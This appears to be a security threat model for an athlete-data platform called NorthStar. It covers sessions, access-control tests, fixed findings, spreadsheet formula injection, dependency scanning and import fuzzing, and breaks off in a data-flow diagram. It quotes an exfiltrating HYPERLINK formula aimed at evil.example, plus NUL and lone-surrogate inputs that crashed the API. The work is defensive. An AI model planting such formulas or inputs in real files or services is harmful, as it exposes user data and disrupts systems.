# NorthStar threat model

Owner: security workstream. Partly written: authentication and sessions are designed in full
below; the sections under "To be written" are not done yet. Do not treat an empty section as
"nothing to do"; treat it as "not written yet."

## Why this matters here

NorthStar holds data about athletes, many of them minors, and exposes it to scouts and
federations. The data has real-world value (talent is money) and real-world sensitivity
(children's records). That combination makes both fraud and privacy first-order concerns,
not compliance checkboxes.

## Assets to protect

- Player personal data, especially minors' identities and biometrics.
- Integrity of performance data (self-submitted data is a fraud surface).
- Account credentials and session tokens.
- The audit log (must stay trustworthy and append-only).

## Actors and roles

- coach, scout, federation, player, admin. Each has a different legitimate scope. See the
  User table in [schema.md](schema.md).

## Top threats (to expand)

1. **Broken access control.** A scout reading a minor's profile without consent, or a coach
   editing players outside their org. Mitigation: RBAC enforced in the API, consent checks
   before exposing minors. Every RBAC case is a test that must pass.
2. **Self-submission fraud.** Players inflating their own stats. Mitigation: anomaly-based
   fraud detection (crosses over with the ML workstream), validation on ingest, audit trail.
   Diaspora submissions (decision 0011) never become a player without a federation reviewer
   who is not the submitter; they are validated against the sport module, checked against the
   players on record (including the same name with a different date of birth), shown with the
   submitter's history, and their seasons are never counted in league analytics. No rate
   limiting yet: the submitter's history is the only brake.
3. **Duplicate / spoofed identities.** Mitigation: duplicate detection, canonical player
   records with merge tracking.
4. **Credential compromise.** Mitigation: argon2id password hashes, short signed sessions in
   an HttpOnly cookie, forgery checks. Designed in full under "Authentication and sessions"
   below, including the gaps that are still open (early revocation, and sign-in limits that
   live in memory only).
5. **Malicious uploads.** Bulk import and document uploads. Mitigation: upload validation,
   type and size checks. The bulk player import (`apps/api/app/services/imports.py`, built
   2026-10-22) works this way: the browser reads the CSV and sends its text, so no file is
   uploaded or stored; the text is capped at 1,000,000 characters and 500 players; unknown
   columns refuse the whole file; a cell that starts like a spreadsheet formula (= + @, or -
   followed by a letter) is refused, so a name cannot run as a formula when exported to Excel
   later; and every row passes the same checks as a player added by hand, signed consent and
   a named guardian for a minor included. Nothing is saved by the preview, the import checks
   the file again rather than trusting it, and one audit record names who imported how many
   rows into which organization. Only coaches (into their own organization) and admins may
   import. Document uploads (consent scans) are not built.

## Authentication and sessions

Built 2026-09-29. Code: `apps/api/app/security.py` (passwords, tokens), `apps/api/app/deps.py`
(reading the session, forgery check), `apps/api/app/routers/auth.py` (sign in, sign out,
`/me`). Tests: `apps/api/tests/test_auth.py` and the sign-in tests in `tests/e2e`.

### How it works

1. `POST /auth/login` takes an email and password. The password is checked against an
   **argon2id** hash (the current OWASP first choice). It is never stored or logged in plain
   text.
2. On success the API signs a token (a JWT, HS256) holding only the user id, issue time and an
   8 hour expiry, and sets it as a cookie that is **HttpOnly** (page scripts cannot read it),
   **SameSite=Lax**, and **Secure** everywhere except local development.
3. Every request re-checks the signature and the expiry, then loads the account **from the
   database**. Role, organization and whether the account is active come from there, never
   from the token, so deactivating an account or changing a role applies on the next request.
4. Scripts and tests can send the same token as `Authorization: Bearer` instead of a cookie.

### Threats and what stops them

| Threat | What stops it | Tested by |
| --- | --- | --- |
| A script injected into the page steals the session | The cookie is HttpOnly; nothing about the session is in localStorage | `test_the_session_cookie_is_invisible_to_page_scripts` (e2e) |
| Another website makes a signed-in user's browser change data (CSRF) | SameSite=Lax, plus every state-changing request with an `Origin` outside the web app's origins is refused with 403 | `test_a_cross_site_write_with_the_cookie_is_refused`, `test_a_cross_site_sign_in_is_refused` |
| Forged or altered token | HS256 signature with a server secret; the algorithm is pinned, so `alg: none` is refused | `test_an_altered_token_is_refused`, `test_an_unsigned_token_is_refused`, `test_a_token_naming_another_user_cannot_be_made_without_the_key` |
| The published development key used against a real deployment | Outside development the API refuses to start unless `JWT_SECRET` is set and at least 32 characters | `test_outside_development_a_weak_signing_key_stops_startup`, `test_a_token_signed_with_another_key_is_refused` |
| Finding out which emails have accounts | One message for wrong email, wrong password and deactivated account; a dummy hash check keeps the timing the same | `test_every_failed_sign_in_looks_the_same` |
| A stolen password database | argon2id, memory-hard; weaker hashes are upgraded at the next sign-in | `test_passwords_are_stored_as_argon2id`, `test_a_cheap_hash_is_upgraded_at_sign_in` |
| A departed staff member keeps access | The account is re-checked on every request | `test_deactivating_an_account_ends_its_session_at_once` |
| Oversized password used to make hashing expensive | Passwords over 1024 characters are refused before hashing | `test_an_oversized_password_is_refused_before_hashing` |
| Sign-ins nobody can account for | Every sign-in, failed sign-in (with the email tried, never the password) and sign-out is in the audit log | `test_sign_ins_are_audited_and_the_password_never_is` |
| Guessing one account's password | After 5 failed sign-ins for an email within 5 minutes, that email is locked for 60 seconds: every attempt answers 429 with `Retry-After`, the right password included, and is written to the audit log as `auth.login_throttled`. Any email can be locked, known or not, so a lock does not reveal which emails have accounts. Code: `apps/api/app/rate_limit.py` | `test_per_email_lockout_returns_429_with_retry_after`, `test_each_refused_sign_in_is_audited`, `test_lock_expires_after_lock_duration` |
| One attacker locks every user out | The limit counts per email only. Behind Docker every browser request arrives from the same gateway address, so a per-address limit would lock everyone out at once | `test_failures_from_one_shared_address_lock_nobody_else_out` |
| A flood of random emails fills the API's memory | At most 10,000 emails are remembered; expired entries are dropped first, then the oldest | `test_random_emails_cannot_grow_memory_without_bound`, `test_emails_are_forgotten_once_their_window_passes` |

### Known gaps (open, and said out loud)

- **Sign-in limits live in memory.** The failure counts reset when the API restarts and are
  not shared between worker processes, so with several workers an attacker gets the limit
  once per worker. One worker is what the Docker setup runs. Next step before running more
  than one: keep the counts in Postgres or another shared store.
- **No per-address limit.** Many emails can be tried from one address (password spraying),
  each up to the per-email limit. Counting by address is only safe once uvicorn sits behind a
  trusted reverse proxy (`--proxy-headers --forwarded-allow-ips=<proxy>`); until then it
  belongs at that proxy (`docs/deployment-checklist.md`).
- **Anyone can lock an email they know** for 60 seconds by failing on purpose. The lock is
  kept short so this is a nuisance, not a lasting denial of service.
- **A stolen token cannot be revoked early.** Signing out deletes the cookie, but a copy of
  the token stays valid until it expires (8 hours). Deactivating the account does stop it at
  once. A server-side session table would close this, at the cost of a lookup per request.
- **No password reset or change flow**, and no second factor. Accounts are created by the
  seed or by an admin.
- **Demo accounts.** Every synthetic account shares one published password
  (`northstar-demo`), listed on the login screen by the development-only `/dev/identities`.
  That is safe only because the data is synthetic and local. Never seed these accounts
  anywhere real.

## The profile summary (local language model)

The player profile carries a few sentences written by a local model (Ollama,
`apps/api/app/services/summary.py`). What could go wrong, and what stops it:

| Threat | What stops it | Tested by |
| --- | --- | --- |
| The summary tells a caller something the page hides from them, such as a flag | The model is given a fact sheet built from the profile after the role and consent filters, so it never sees what the caller may not; a reply that names any kind of flag the sheet does not hold is withheld | `test_a_player_reading_their_own_summary_gets_no_flags` |
| The model invents a number about a child | Every number in the reply, digits or words, must be on the fact sheet or a rounding of one; otherwise the whole summary is withheld and the page says so | `test_a_summary_with_an_invented_number_is_withheld`, `test_any_number_that_gets_through_is_on_the_sheet` |
| The model compares a child with others in words the check cannot test ("faster than most") | The sheet gives every comparison as a percentage; a reply that compares in words instead ("most", "above average", "out of", "top N%") is withheld | `test_a_comparison_in_words_is_caught`, `test_the_other_mistakes_the_model_made_are_caught` |
| The model says a flag is absent when it is open, or judges a child ("not impressive"), or forecasts something other than height | Each is withheld: the sheet never says a flag is absent, never judges, and forecasts only height | `test_the_other_mistakes_the_model_made_are_caught` |
| Finding out a hidden player exists through the summary endpoint | The same 404 as the profile, before the model is asked anything | `test_a_player_the_caller_may_not_see_is_404` |
| Player data leaving the machine | The model runs locally in docker-compose; no hosted LLM is called | (configuration: `OLLAMA_URL`) |

Known gaps. The checks prove that every number is on the sheet and that a set of known
mistakes is absent. They do not prove each sentence is true: a real number attached to the
wrong fact (the season rate given as the match rate) passes, and so does a wrong sentence that
trips no pattern. Every pattern above comes from a mistake the model made in an evaluation
where each reply was read against its sheet by hand; the PR that added this reports how many
shown summaries were still wrong on a sample the checks were not built from. The screen
labels the text as generated, and the reply is shown as plain text, never as HTML.

## API access control matrix and OWASP security review

Automated tests in `apps/api/tests/test_route_matrix.py` and `apps/api/tests/test_owasp_api_security.py` verify access rules and selected OWASP API Security Top 10 risks against the FastAPI application.

- **Route access matrix (`apps/api/tests/test_route_matrix.py`)**: Maps all 59 registered `(METHOD, path)` routes across six caller profiles: `signed_out`, `coach_a`, `scout`, `federation`, `player_self`, and `admin`.
- **Automatic completeness check (`test_route_matrix_covers_every_registered_route`)**: Fails if a route is added or removed without updating `ROUTE_MATRIX`.
- **Every request is one that works.** Each row uses real ids from the test fixtures and records made for it (a tagged event, an open flag, a real merge, diaspora submissions, a club with a season of team stats, shortlist entries) and a valid body. So `allow` means a `2xx` answer. `not_found` (`404`) is used only where hiding the record is the rule, and `no_club` (`400`, checked by its message) only for `GET /events`, which lists one club's matches and is asked by an account with no club.
- **What the stricter matrix corrected.** An earlier version counted any answer below `500` other than `401`/`403` as allowed, and used random ids and empty bodies, so most of its `allow` rows were really `404` or `422`. Made strict, fifteen cells turned out to be something else, and the table now says what the API does: a scout, federation staff and an admin listing a match's tags (`GET /events`) are told their account has no club (`400`); deleting or editing another academy's match tag is `404` for a scout, federation staff and a player; a player comparing two players is `404` (they may open only one); another user's diaspora submission is `404` to a coach, a player and an admin; federation staff may read but not edit a scout's submission (`403`). None of these is a hole: each one hides or refuses as the rules in `apps/api/app/services/access.py` say. Resource-specific tests stay in `test_access_control.py` and each feature's tests.

### OWASP API Security Top 10 check outcomes

| Check | Outcome | Notes |
|---|---|---|
| **IDOR / BOLA** (cross-organization coach, unconsented minor probes, cross-player and submission reads) | tested, nothing found | Unauthorized object lookups return `404` to avoid disclosing whether a resource exists. |
| **Response field leakage** (`password_hash`, withheld search cards, hidden flags) | tested, nothing found | Withheld search cards omit `fullName`, `knownAs`, `dateOfBirth`, and `organizationName`; `/me` omits password fields; player self-profiles return empty `flags`. |
| **Mass assignment** (`isMinor`, `status`, `role`, `reviewReason`) | tested, nothing found | Server-controlled fields ignore client-supplied overrides on `POST /players` and `POST /submissions`. |
| **CSRF / Origin check** (cookie writes with foreign `Origin`) | tested, nothing found | State-changing requests with a foreign `Origin` are refused with `403`. |
| **Oversized, malformed, and formula-like bulk imports** | tested, nothing found | The CSVs use the import template's columns, and a control case shows a correct row is read past the header. A file over 1,000,000 characters is refused (`422`, `string_too_long` on `csv`); an unknown column is refused naming only that column; a cell starting like a spreadsheet formula (`=CMD...`) rejects its row with that reason and creates no player (`_looks_like_formula` in `apps/api/app/services/imports.py`). |
| **Verbose error messages** (`401`, `403`, `404`, `422`) | tested, nothing found | Error responses must not expose stack traces, SQL statements, database details, or secret values. |
| **Post-logout cookie reuse** (`POST /auth/logout` followed by `GET /me`) | known gap, confirmed | Not a new finding: it is "A stolen token cannot be revoked early" under Known gaps in "Authentication and sessions" above. The test confirms it, and confirms that deactivating the account stops the copied cookie at once. |
| **Body validation before role check on import routes** | finding, fixed (see below) | A role that may not import now gets `403` before the body is read, on all four import routes. |

### Documented findings

#### Finding 1 (fixed): Bulk import routes validated request bodies before role authorization

- **Title**: `/players/import` and `/results/import` can return `422` instead of `403` to unauthorized callers who send invalid payloads.
- **Steps to reproduce**:
  1. Authenticate as `scout` or `player_self`.
  2. Send `POST /players/import` or `POST /results/import` with an invalid or missing `csv` field.
  3. Observe that request-body validation may return `422` before the role authorization check runs.
- **What an attacker gains**: Minor schema disclosure. FastAPI's `422` validation response can reveal the expected field name, `csv`, to a role that is not authorized to use the endpoint.
- **Severity**: Low.
- **Fix**: Fixed. The role checks moved into dependencies, `require_player_importer` (`apps/api/app/routers/players.py`, coaches and admins) and `require_results_importer` (`apps/api/app/routers/results.py`, federation staff and admins), following `require_reviewer` in `apps/api/app/routers/integrity.py`. FastAPI resolves dependencies before it validates the body, so a disallowed role gets `403` on `/players/import`, `/players/import/preview`, `/results/import` and `/results/import/preview` whatever fields it sends. Which organization imported players join still depends on the body, so it is still decided in the handler (`may_create_player`).
- **What is left, and why it is fine**: a body that is not JSON at all is still a `422`, for every role and on every route, because FastAPI decodes the JSON before any dependency runs (`require_reviewer` behaves the same). That answer is generic (`json_invalid`) and names no field, so it tells the caller nothing about what the route expects.
- **Tested by**: `test_bulk_import_refuses_a_disallowed_role_before_reading_the_body`, `test_bulk_import_body_that_is_not_json_names_no_field` and `test_bulk_import_still_validates_the_body_for_an_allowed_role` in `apps/api/tests/test_owasp_api_security.py`.

## Opponents and the table tennis rating

A table tennis match row names the other player (`performance_entry.opponent_player_id`), and
the profile rates each player from who they played (`apps/api/app/services/rating.py`, decision
0004). Opponents are often children. What could go wrong, and what stops it:

| Threat | What stops it | Tested by |
| --- | --- | --- |
| A profile reveals a child to someone who may not see that child | The opponent's name and profile link are sent only when the caller could open that opponent's own profile (`may_view`); otherwise the row says "a registered player". A player looking at their own record sees no opponent's name at all | `test_an_opponent_is_named_only_to_someone_who_may_open_their_profile` |
| Storing data about a child who never joined | An opponent who is not on the platform leaves nothing in the row: no name, no id, only the result | generator tests: `test_about_a_third_of_matches_are_against_outsiders` |
| Rating a child whose guardian withdrew analytics consent, or using their points to rate others | They get no rating, and every match involving them is left out of everyone's rating | `test_withdrawn_analytics_consent_takes_a_player_out_of_every_rating` |
| Faking strength by claiming wins over strong players | A self-submitted result counts only once the opponent logs the same match or it comes from a trusted source; until then it shows on the record, marked "not counted" | `test_an_unconfirmed_self_submitted_win_does_not_count` |
| A merged duplicate splits a person's record, or keeps an old spelling on screen | Matches against a merged record are attributed to the record it was merged into, under the current name | `test_a_match_against_a_merged_duplicate_belongs_to_the_surviving_record` |

Known gaps. An opponent's strength going into a month is sent even when their name is not,
because it is what makes a result readable and it does not say who they were. With very few
players in a gender and age band, a strength next to a date could narrow down who it was; at
national scale that is unlikely, but it has not been measured. Two players who both
self-submit the same invented match confirm each other; the planned mirrored-row fraud check
(decision 0004, open decision 3) is what would catch that.

## Hardening request input

Two findings from the security testing of the API (team plan, task 6.6), on a local copy loaded
with the synthetic dataset. They continue the numbering of the findings in "API access control
matrix and OWASP security review". Both are fixed, and each fix has tests that fail without it
(`apps/api/tests/test_request_guards.py`).

#### Finding 2: A NUL character in text answered 500 Internal Server Error

- **Steps to reproduce**: send a NUL character (`\u0000` in JSON, `%00` in a query string) in any
  text the API stores or filters on. For example, without signing in,
  `POST /auth/login` with the email `a\u0000b@x`.
- **What happened**: PostgreSQL text cannot hold a NUL, so the database refused the statement and
  the API answered 500. Twelve routes did this: sign-in, adding a player, both imports, a consent
  withdrawal, tagging an event, the shortlist note, a diaspora submission, and the filters of
  `GET /events`, `GET /submissions` and `GET /players/{id}/events`.
- **What an attacker gains**: no data, since each failed request saved nothing and the answer
  carried no detail. But anyone, signed in or not, could produce server errors at will and bury
  real errors in the log, and a failed sign-in sent this way left no audit record, because the
  audit row was what failed.
- **Severity**: low.
- **Fix**: `apps/api/app/request_guards.py` refuses a NUL anywhere in the path, query string or
  body with 422 and a plain message, before any route runs, so routes added later are covered
  too. A text that only mentions the six characters `\u0000` is not refused.

#### Finding 3: One search request could keep the API busy for 15 seconds

- **Steps to reproduce**: signed in as any role, `POST /search` with a 20 MB `query`.
- **What happened**: the query had no length limit, and this request took 15.2 seconds to answer,
  all of it the server working.
- **What an attacker gains**: a few accounts sending these in parallel slow or stop the API for
  everyone.
- **Severity**: medium.
- **Fix**: `query` is limited to 300 characters, like the assistant's question
  (`apps/api/app/schemas/views.py`); the same request is now refused in under a second.
- **Still open, for deployment**: the API has no overall limit on the size of a request body.
  That belongs at the reverse proxy in front of it (`docs/deployment-checklist.md`, "Limit the
  size of a request body at the reverse proxy").

## Spreadsheet formula injection

A spreadsheet program (Excel, LibreOffice, Google Sheets) reads a cell that starts with `=`,
`+`, `-` or `@` as a formula. If NorthStar writes a name like `=HYPERLINK("http://evil.example/?x="&A2,"click")`
into a CSV and a person opens it, the formula runs on their machine: it can send other cells to
an outside site, or, in older Excel with external content allowed, start a program. Names are not
always typed by the team: a player's self-submitted profile and a bulk import both write them, and
the API accepts any characters in a name, as it should for Arabic and foreign names.

Every place NorthStar writes a CSV, checked on a local copy (2026-12-22):

| File | Who opens it | Data in it | Outcome |
|------|--------------|------------|---------|
| `pairs.csv` from `ml/identity/labels.py` (`sample`) | a reviewer, in Excel (written as UTF-8 with a BOM for that) | players' names, nicknames, positions and club names from the database | **Was vulnerable, fixed.** A name starting with `=`, `+`, `-` or `@` was written as it was, so Excel would run it. Every cell now goes through `spreadsheet_safe`, which puts an apostrophe in front of a value that starts with one of those characters, a tab or a carriage return. The reviewer still sees the whole name, with the apostrophe in front |
| `northstar-players-template.csv`, `northstar-results-template.csv` (the import pages) | a coach, to fill in | the column names only, fixed in the code | Safe: no data goes in |
| the tracking output from `ml/vision/track.py` | a developer | frame numbers, track ids, box coordinates and the model's own role and team labels | Safe: nothing a person typed |

The API returns no CSV, and the web app offers no other download. Tests:
`ml/tests/test_identity.py`, `test_the_sample_never_writes_a_cell_a_spreadsheet_would_run`
(a name, nickname, position and club with each of the six starting characters) and
`test_an_ordinary_name_is_written_unchanged` (Arabic, an apostrophe, hyphens inside a name).
A new CSV that people open must use `spreadsheet_safe` too.

## Dependency and image scanning

Team plan, task 3.6. Most of NorthStar's code is other people's: Python packages, npm packages
and the Debian and Node base images. `.github/workflows/security.yml` checks them on every pull
request, on every merge to main, and every Monday:

| Job | Tool | What it reads |
| --- | --- | --- |
| `python` | pip-audit | `data/pipelines/requirements.txt` (which pulls in the API's pins), `apps/api/requirements-dev.txt`, `ml/requirements.txt`, and `ml/vision/requirements.txt` without its Windows-only line |
| `web` | npm audit | the root `package-lock.json`, with the postcss override applied |
| `image (api, seed, web)` | Trivy | each image built from its Dockerfile, the same way `docker/docker-compose.yml` builds it |

Every finding is either fixed or accepted with a reason. The accepted ones are listed by id in
`.github/security/pip-audit-accepted.txt` and `.github/security/trivyignore.yaml`. Any finding
not in either file fails the check. Each Trivy entry is tied to the package version or the
folder it was found in, so an upgrade that leaves an advisory open is reported again.

What the image scan counts: HIGH and CRITICAL findings that have a fixed version. A finding with
no fix published cannot be cleared by upgrading, and on the day of the first scan most of those
were in base-image tools the running app never calls (`mount`, `login`, the `systemd-homed`
library). They are accepted as a group, and the weekly run picks each one up once a fix is out.
pip-audit has no severity filter, so every Python advisory counts.

### What the first scan found, and the outcome

Scanned on a local copy of main at `379e7b5`. Only the copy was tested.

| Finding | Where | Outcome |
| --- | --- | --- |
| Next.js 15.5.26: seven advisories, the worst an unauthenticated remote code execution in image optimisation with SVG files | web app | **Fixed**: 15.5.29 |
| cross-spawn, minimatch, typescript-eslint, sharp (libvips), source-map-js, postcss-selector-parser | web app, mostly build and lint tools | **Fixed**: `npm audit fix`, no major upgrades. `npm audit` now reports 0 |
| python-dotenv 1.0.1: `set_key()` follows symbolic links | API, through pydantic-settings | **Fixed**: 1.2. NorthStar never calls `set_key()` |
| The web image installed Next's nested postcss 8.4.31, the copy the root override exists to replace | web image | **Fixed**: the image installs from `apps/web/package.json` alone, so npm never saw the root override. The same override is now in that file too |
| Debian packages with a fixed version (openssl, glibc and zstd in the Python images; gnutls, perl, zlib, pam, apt, pcre2 and util-linux in the web image) | all images | **Fixed**: `apt-get upgrade` in each Dockerfile |
| wheel 0.45.1 and jaraco.context 5.3.0, vendored inside the base image's setuptools | API and seed images | **Fixed**: setuptools upgraded in the image |
| Starlette 0.46.2: 7 advisories, among them a crafted Range header, multipart form limits, and the request URL rebuilt from an unchecked Host header | API | **Fixed**: FastAPI 0.115 to 0.168, which brings Starlette 1.10 |
| Pillow 11.3.0: 59 advisories, all in decoding or writing image files | API, through fastembed | **Accepted for now**, reason `pillow-via-fastembed` below |
| tar, cross-spawn, minimatch and others inside the npm that shipped with `node:20-slim` (39 findings) | web image | **Partly fixed**: the image is on `node:22-slim` with npm 11.21.3, which leaves 22, all in npm's copy of tar. Those are **accepted for now**, reason `npm-in-node-image` below |
| pytest 8.3.5: a predictable `/tmp/pytest-of-{user}` folder another local user could take over | tests only | **Accepted**, reason `pytest-tmpdir` below |

### Accepted findings

- **`starlette-via-fastapi`** (closed). Starlette was held below 0.47 by FastAPI 0.115. The API
  is now on FastAPI 0.168 and Starlette 1.10, and the full API suite gave the same result before
  and after (1331 passed, 5 skipped, on main after #185). One behaviour stays, because it is how
  every web framework does it: the redirect for a missing or extra trailing slash puts the
  request's `Host` header in its `Location`. A browser only sends its own host, so this matters
  only if a shared cache in front of the API stores a redirect built from someone else's
  request. A reverse proxy that answers only for NorthStar's own host name closes it
  (`docs/deployment-checklist.md`, "Answer only for NorthStar's own host name at the reverse
  proxy").
- **`pillow-via-fastembed`**. fastembed 0.7 caps Pillow below 12, and every fix is in 12.1.1
  or later. Pillow is there for fastembed's image models. NorthStar runs only a text model, and
  no API code opens an image. No route takes an uploaded image, so an attacker has no way to
  hand Pillow a crafted file. **Ends when** fastembed is upgraded (0.9 allows Pillow 13). That
  needs a decision first, and a check that the search embeddings, and so the published search
  scores, do not move. A 60th advisory, CVE-2026-137940 (a crash in `ImageMath` integer division
  on a crafted TIFF, no fixed version yet), was published after the first scan and is accepted
  for the same reason: no NorthStar code imports Pillow at all, so `ImageMath` is never called.
- **`npm-in-node-image`**. Node 20 reached end of life in April 2026, so the image moved to
  `node:22-slim`, and npm 11.21.3, pinned exactly so the image cannot change without a commit,
  replaces the npm 10 that ships with it. That took the findings from 39 to 22, all in npm's own
  copy of `tar` 7.5.22. The fixes are in `tar` 8, and no npm release includes it yet (checked
  with npm 11.21.3, the latest npm 11, and npm 12.2.3, which also bundles `tar` 7.5.22). These
  are inside the npm program, not packages of the web app (the app's own are covered by the
  `web` job, which is clean). npm runs while the image is built and to start the dev server. It
  never unpacks an archive that a user supplies. **Ends when** an npm release ships `tar` 8.
  Because the version is pinned, that takes a commit: raise the pin in `apps/web/Dockerfile`,
  and once the image scan passes without them, delete these entries.
- **`pytest-tmpdir`**. pytest runs only on a developer's own machine and on a GitHub runner
  that is thrown away after the job, with no other users on it. Nothing ships with pytest in
  it. **Ends when** pytest is upgraded to 9.0.3 or later, in a pull request that shows the
  suites still pass.

**Not covered.** A package can be malicious with no advisory published, and a scan cannot
see that. Pinned versions and the lockfile limit what changes without a review. The
optional video environment is scanned, but nothing installs it automatically.

## Import fuzzing

Malformed files against the two bulk imports, `POST /players/import` and `POST /results/import`
with their previews (team plan, task 3.6), on a local copy. These two routes take a whole
spreadsheet from a person, so they see whatever Excel, a phone or a broken export makes. The
bar: every file is answered cleanly (a 200 with every row's verdict, or a 422 that says why,
never a 500), and nothing is half written (what the database gains is exactly what the answer
says was saved, and a file refused as a whole saves nothing).

About 80 files were tried: other encodings (UTF-16, Windows-1256, Latin-1 mojibake, a byte
order mark, NUL characters, lone surrogates), huge input (a 900,000 character cell, 5,000
extra cells, 501 rows, 20,000 games in one cell, a 50,000 digit score), broken quotes and line
ends, and Arabic edge cases (right-to-left marks, tatweel, diacritics, zero-width characters,
Arabic-Indic digits, the Arabic comma). They are kept as tests in
`apps/api/tests/test_import_fuzz.py`, and the 22 marked "found here" fail without the fixes
below. They continue the numbering of "Hardening request input".

Most of it already held: the NUL guard (finding 2), the formula check, the size and row limits,
and the row checks refused each bad file or row with a reason, and the import's one transaction
meant a refused file saved nothing. Four things did not.

#### Finding 4: Half of a character (a lone surrogate) answered 500

- **Steps to reproduce**: send a JSON body with a lone surrogate, the escape `\udcff` or the raw
  bytes `ED B3 BF`, in any text. For example, without signing in, `POST /auth/login` with the
  email `a\udcff@x.eg`, or a player import with that in a name.
- **What happened**: Python reads it as a string, but cannot write it as UTF-8, so the API
  answered 500 when it wrote the text to the database or back in its answer: both imports and
  their previews, adding a player, and sign-in.
- **What an attacker gains**: the same as finding 2. No data, but server errors at will, signed
  in or not.
- **Severity**: low.
- **Fix**: `apps/api/app/request_guards.py` refuses a lone surrogate in a body with 422, next to
  the NUL check, on every route. A whole character written as two halves (an emoji is
  `\ud83c\udfc6`) is let through. Query strings and paths are decoded with replacement
  characters and cannot carry one.

#### Finding 5: A date in year 0 answered 500

- **Steps to reproduce**: a player import with the date of birth `0000-01-01`, or
  `POST /players` with it.
- **What happened**: pydantic 2.9 raised a plain `ValueError` for year 0 instead of a validation
  error, so neither the import's row check nor FastAPI's request check caught it.
- **Severity**: low.
- **Fix**: pydantic 2.10 (`apps/api/requirements.txt`), the first release that answers a
  validation error for it. The full API suite gave the same result on 2.9.2 and 2.10.6: 1391
  passed, 5 skipped, 7 warnings.

#### Finding 6: A file saved in another encoding was imported with unreadable names

- **Steps to reproduce**: save a players file from Excel as plain "CSV" on Windows set to Arabic,
  which writes Windows-1256, and import it.
- **What happened**: the browser reads the file as UTF-8 (`file.text()`), so every Arabic letter
  arrived as U+FFFD, the replacement character. The import accepted the rows and saved players
  named with nothing but U+FFFD, and the original names cannot be recovered from that.
- **What an attacker gains**: nothing; this is a mistake anyone makes. But it writes wrong
  records about real children, which is exactly what the import must not do.
- **Severity**: medium.
- **Fix**: both imports refuse a file that holds U+FFFD as a whole (`_read` in
  `apps/api/app/services/imports.py`), name the first such line, and say to save as "CSV UTF-8".
  The page itself does not mention the encoding yet; that is a small follow-up for the import
  screens.

#### Finding 7: An invisible name counted as a name, including a minor's guardian

- **Steps to reproduce**: add a minor, by hand or by import, with the guardian's name set to a
  zero-width space (`\u200b`), two right-to-left marks, or a Hangul filler (`\u3164`). Or submit
  a diaspora player whose name or club is only zero-width spaces.
- **What happened**: a name was checked only for spaces, so these were accepted. For a minor,
  that met the rule that a named guardian signs the consent form, with no name a person could
  read. A player or submission could also be saved with a name that looks empty.
- **What an attacker gains**: a coach could add a child without naming a guardian, which is the
  consent safeguard this project treats as first class. It needs a coach's account, and the
  record shows who added the child.
- **Severity**: medium.
- **Fix**: `visible_length` in `apps/api/app/schemas/writes.py` counts only letters and digits
  (Unicode categories L and N), leaving out the four Hangul fillers, which are letters that draw
  nothing. So spaces, format characters, the Braille blank (U+2800), a variation selector and
  marks with no letter count for nothing. A guardian's name or a `known_as` with no letter is
  treated as none, and a player's name needs two. Diaspora submissions use the same count
  (`apps/api/app/schemas/submissions.py`). Marks are not removed from a name that has letters,
  because Arabic text uses them. The first version counted every character outside the space
  and format categories; review found that the Hangul filler, the Braille blank and a lone
  mark still passed, and that `known_as` was not checked when a player is added.

#### Accepted

- **Mojibake that is still valid text**, such as `Ã˜Â£Ã˜Â­` (a UTF-8 file read as Latin-1
  somewhere before it reached the browser), is imported as written. It is made of real letters,
  and no check can tell it from a real name without guessing. The coach sees each name in the
  preview before importing.
- **Bidirectional control characters** (U+202A to U+202E, U+2066 to U+2069) in a name are kept.
  They can make a name display in a misleading order, but Arabic and mixed text uses them
  legitimately, and every name is shown as plain text, never as a link or a command.
- **One row refused, the rest saved** is how both imports are designed, not a half write: the
  preview lists every row's verdict first, the import saves the ready rows in one transaction
  and lists the rejected ones to fix and upload again.

## Withdrawn analytics consent

A guardian signs one form at sign-up and can withdraw any part of it later. Analytics consent
covers anything that ranks, scores or flags a child as a talent, and using their data to rank
anyone else. Withdrawing it has to reach every one of those, not just the screen in front of
the coach.

| Threat | What stops it | Tested by |
| --- | --- | --- |
| Percentile bars for a child whose analytics consent was withdrawn, or their readings in everyone else's cohort | No percentiles, and the profile says why; their readings leave the cohort reference, which rebuilds on the next request after a consent change | `test_a_withdrawn_player_gets_no_percentiles_and_is_told_why`, `test_a_withdrawn_players_readings_leave_everyone_elses_cohort` |
| A talent flag (overlooked talent, breakout) still shown after a withdrawal | Hidden on the profile, the squad table and in search. The row is kept, since consent can be given again | `test_talent_flags_are_hidden_and_integrity_flags_stay`, `test_a_hidden_talent_flag_is_kept_not_deleted` |
| A withdrawal used to hide a falsified record from review | Fraud, duplicate and anomaly flags stay visible. They protect the platform and other children, and are not talent analytics | `test_talent_flags_are_hidden_and_integrity_flags_stay` |
| The local language model writing a summary about the child | No summary is written and the model is not asked; the profile says why. A model writing about a child is analytics on their data, however carefully its sentences are checked | `test_no_summary_is_written_without_analytics_consent` |
| A scout search ranking the child, or ranking others against them | No search concept matches them, and their records leave the statistics table the stat concepts rank against | `test_a_body_concept_stops_matching_a_withdrawn_player`, `test_an_overlooked_search_stops_matching_a_withdrawn_player`, `test_a_withdrawn_players_matches_leave_the_statistics_table` |

A withdrawal is recorded with `POST /players/{id}/consent/withdraw` (the profile's "Record a
consent withdrawal"). Anyone who may edit the record may record it: the player's coach, an
admin, or the player. Scouts and federation staff may not, since they do not hold the form.
It is audited, keeps the earlier grant on record with its end date, and for a minor names the
guardian (`test_consent_withdrawal.py`).

Known gaps. Withdrawing `data_storage` is refused, because it means erasing the record, and
erasure is not built. A withdrawn purpose cannot be granted again yet. The flags themselves are still computed by the offline job (`ml/write_flags.py`), which reads
the generator's export and does not know about consent; hiding is a read rule in the API.

## Data-flow diagram and trust boundaries

The diagram below shows how data moves between external actors, the web app, the API, the local language model, the database, and the ingestion pipelines. Dashed boxes mark trust boundaries where data crosses between different privilege or trust levels.

```mermaid
flowchart TB
    subgraph TB_EXT["Trust Boundary: External / Untrusted"]
        USER["User Browser (Coach, Scout, Federation, Player, Admin)"]
        FS_API["External FootyStats API (api.football-data-api.com)"]
        CSV["Coach CSV / Results Spreadsheets"]
    end

    subgraph TB_PIPE["Trust Boundary: Local Ingestion Pipeline (Host / CLI)"]
        FETCH["data/pipelines/footystats/fetch.py"]
        CACHE["Local Cache Folder (outside repo, real player data)"]
        LOAD["data/pipelines/footystats/load.py"]
        SYNTH["data/pipelines/synthetic/ (synthetic data only)"]
    end

    subgraph TB_APP["Trust Boundary: Application Tier (Docker / Local)"]
        WEB["Next.js Web App (:3000)"]
        API["FastAPI API (:8000, Auth, RBAC, Validation, Audit)"]
    end

    subgraph TB_DATA["Trust Boundary: Data & Local AI Tier"]
